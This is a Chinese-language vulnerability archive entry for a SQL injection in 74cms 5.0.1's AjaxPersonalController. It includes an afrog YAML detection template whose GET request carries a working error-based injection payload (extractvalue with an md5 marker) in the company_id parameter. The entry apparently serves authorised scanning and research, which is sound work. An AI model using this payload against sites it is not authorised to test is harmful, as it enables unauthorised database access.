---
title: '74cms-ajax-personal-controller-class-php-sqlinject: 74 CMS 5.0.1 SQL 注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 74 cms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/74cms-ajax-personal-controller-class-php-sqlinject.yaml
biupoc_url: https://poc.biu.life/ti/gok4s1kULQYwSCLxCXJzTNd2q1m33roR-LPMtgo1Y94mfeY4ACBsxCDX4R2mL_-sIz5eg1HFvzOMaJHiGGFcKFfY9w7moODQUzraKOG7hGt33OHpmTd3VOMl-0V1h2Yu1NMGHehgZQwgZg
references:
- https://github.com/possib1e/vuln/issues/3
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/74cms/74cms%20v5.0.1%E5%89%8D%E5%8F%B0sql%E6%B3%A8%E5%85%A5/
- https://www.cnblogs.com/TJWater/p/14780067.html
- https://github.com/Arvinthksrct/alltemplate/blob/main/74cms-sqli.yaml
- https://s4e.io/tools/74cms-sql-injection
---

# 74cms-ajax-personal-controller-class-php-sqlinject: 74 CMS 5.0.1 SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gok4s1kULQYwSCLxCXJzTNd2q1m33roR-LPMtgo1Y94mfeY4ACBsxCDX4R2mL_-sIz5eg1HFvzOMaJHiGGFcKFfY9w7moODQUzraKOG7hGt33OHpmTd3VOMl-0V1h2Yu1NMGHehgZQwgZg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：74 cms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

74cms 5.0.1 前台AjaxPersonalController.class.php存在SQL注入漏洞 app="骑士-74CMS"

## PoC

```yaml
id: 74cms-ajax-personal-controller-class-php-sqlinject

info:
  name: 74 CMS 5.0.1 SQL 注入漏洞
  author: jinqi
  severity: high
  verified: false
  description: |-
    74cms 5.0.1 前台AjaxPersonalController.class.php存在SQL注入漏洞 app="骑士-74CMS"
  reference:
    - https://www.cnblogs.com/TJWater/p/14780067.html
  tags: 74cms,sqli
  created: 2025/03/21

rules:
  r0:
    request:
      method: GET
      path: /index.php?m=&c=AjaxPersonal&a=company_focus&company_id[0]=match&company_id[1][0]=aaaaaaa") and extractvalue(1,concat(0x7e,md5(99999999))) -- a
    expression: response.body.bcontains(b"ef775988943825d2871e1cfa75473ec")
expression: r0()
```

独立文件：[`pocs/2025/2025_74cms-ajax-personal-controller-class-php-sqlinject-74-cms-5-0-1-sql-注入漏洞.yaml`](../../pocs/2025/2025_74cms-ajax-personal-controller-class-php-sqlinject-74-cms-5-0-1-sql-注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/74cms-ajax-personal-controller-class-php-sqlinject.yaml
- https://github.com/possib1e/vuln/issues/3
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/74cms/74cms%20v5.0.1%E5%89%8D%E5%8F%B0sql%E6%B3%A8%E5%85%A5/
- https://www.cnblogs.com/TJWater/p/14780067.html
- https://github.com/Arvinthksrct/alltemplate/blob/main/74cms-sqli.yaml
- https://s4e.io/tools/74cms-sql-injection
